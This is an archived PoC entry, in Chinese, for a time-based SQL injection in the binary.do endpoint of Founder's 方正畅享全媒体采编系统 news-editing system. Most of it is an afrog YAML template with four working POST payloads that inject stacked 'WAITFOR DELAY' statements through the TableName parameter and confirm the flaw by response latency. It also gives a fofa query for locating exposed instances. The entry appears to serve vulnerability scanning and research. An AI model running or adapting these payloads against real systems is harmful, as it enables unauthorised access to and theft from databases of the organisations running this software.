---
title: 'founder-binary-do-sqli.yaml: 方正畅享全媒体采编系统 binary.do SQL注入'
cve: ''
severity: 高危
type: ''
vendor: 方正
product: 方正畅享全媒体采编系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/founder-binary-do-sqli.yaml
biupoc_url: https://poc.biu.life/ti/oGjZp-HHxcDcqKEftR_AXBfnkTNEcX9OU3SqeJR8-2pNWgnQ4101pDrBrko4d20K8W9f23B7mVgGataTfCR3aBsfqkqzD5Fb19Be-8t5u8hYQOpIck2f2JbZFDP9KJexhKa8mpW19OHIOA
references:
- https://github.com/adminlove520/pocWiki/blob/main/%E6%96%B9%E6%AD%A3%E7%95%85%E4%BA%AB%E5%85%A8%E5%AA%92%E4%BD%93%E6%96%B0%E9%97%BB%E9%87%87%E7%BC%96%E7%B3%BB%E7%BB%9Fbinary.do%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2828119.html
- https://github.com/Nriver/wy876-POC
- https://cn-sec.com/archives/tag/%E6%96%B9%E6%AD%A3%E7%95%85%E4%BA%AB%E5%85%A8%E5%AA%92%E4%BD%93%E6%96%B0%E9%97%BB%E9%87%87%E7%BC%96%E7%B3%BB%E7%BB%9F
---

# founder-binary-do-sqli.yaml: 方正畅享全媒体采编系统 binary.do SQL注入

> 数据来源：[BiuPoC](https://poc.biu.life/ti/oGjZp-HHxcDcqKEftR_AXBfnkTNEcX9OU3SqeJR8-2pNWgnQ4101pDrBrko4d20K8W9f23B7mVgGataTfCR3aBsfqkqzD5Fb19Be-8t5u8hYQOpIck2f2JbZFDP9KJexhKa8mpW19OHIOA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：方正畅享全媒体采编系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

方正畅享全媒体采编系统binary.do存在SQL注入漏洞，攻击者通过漏洞可以获取数据库敏感信息。fofa: app="FOUNDER-全媒体采编系统"

## PoC

```yaml
id: founder-binary-do-sqli.yaml

info:
  name: 方正畅享全媒体采编系统 binary.do SQL注入
  author: zan8in
  severity: high
  verified: false
  description: |-
    方正畅享全媒体采编系统binary.do存在SQL注入漏洞，攻击者通过漏洞可以获取数据库敏感信息。
    fofa: app="FOUNDER-全媒体采编系统"
  tags: sqli,方正,方正畅享全媒体采编系统
  created: 2025/03/10

rules:
  r0:
    request:
      method: POST
      path: /newsedit/newsplan/task/binary.do
      body: |
        TableName=DOM_IMAGE+where+REFID%3D-1+union+select+%271%27%3B+WAITFOR+DELAY+'0:0:6';select+DOM_IMAGE+from+IMG_LARGE_PATH&FieldName=IMG_LARGE_PATH&KeyName=REFID&KeyID=1
    expression: |
      response.status == 200 && 
      response.latency <= 8000 &&  
      response.latency >= 6000
  r1:
    request:
      method: POST
      path: /newsedit/newsplan/task/binary.do
      body: |
        TableName=DOM_IMAGE+where+REFID%3D-1+union+select+%271%27%3B+WAITFOR+DELAY+'0:0:10';select+DOM_IMAGE+from+IMG_LARGE_PATH&FieldName=IMG_LARGE_PATH&KeyName=REFID&KeyID=1
    expression: |
      response.status == 200 && 
      response.latency <= 12000 &&  
      response.latency >= 10000
  r2:
    request:
      method: POST
      path: /newsedit/newsplan/task/binary.do
      body: |
        TableName=DOM_IMAGE+where+REFID%3D-1+union+select+%271%27%3B+WAITFOR+DELAY+'0:0:6';select+DOM_IMAGE+from+IMG_LARGE_PATH&FieldName=IMG_LARGE_PATH&KeyName=REFID&KeyID=1
    expression: |
      response.status == 200 && 
      response.latency <= 8000 &&  
      response.latency >= 6000
  r3:
    request:
      method: POST
      path: /newsedit/newsplan/task/binary.do
      body: |
        TableName=DOM_IMAGE+where+REFID%3D-1+union+select+%271%27%3B+WAITFOR+DELAY+'0:0:10';select+DOM_IMAGE+from+IMG_LARGE_PATH&FieldName=IMG_LARGE_PATH&KeyName=REFID&KeyID=1
    expression: |
      response.status == 200 && 
      response.latency <= 12000 &&  
      response.latency >= 10000
expression: r0() && r1() && r2() && r3()
```

独立文件：[`pocs/2025/2025_founder-binary-do-sqli-yaml-方正畅享全媒体采编系统-binary-do-sql注入.yaml`](../../pocs/2025/2025_founder-binary-do-sqli-yaml-方正畅享全媒体采编系统-binary-do-sql注入.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/founder-binary-do-sqli.yaml
- https://github.com/adminlove520/pocWiki/blob/main/%E6%96%B9%E6%AD%A3%E7%95%85%E4%BA%AB%E5%85%A8%E5%AA%92%E4%BD%93%E6%96%B0%E9%97%BB%E9%87%87%E7%BC%96%E7%B3%BB%E7%BB%9Fbinary.do%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2828119.html
- https://github.com/Nriver/wy876-POC
- https://cn-sec.com/archives/tag/%E6%96%B9%E6%AD%A3%E7%95%85%E4%BA%AB%E5%85%A8%E5%AA%92%E4%BD%93%E6%96%B0%E9%97%BB%E9%87%87%E7%BC%96%E7%B3%BB%E7%BB%9F
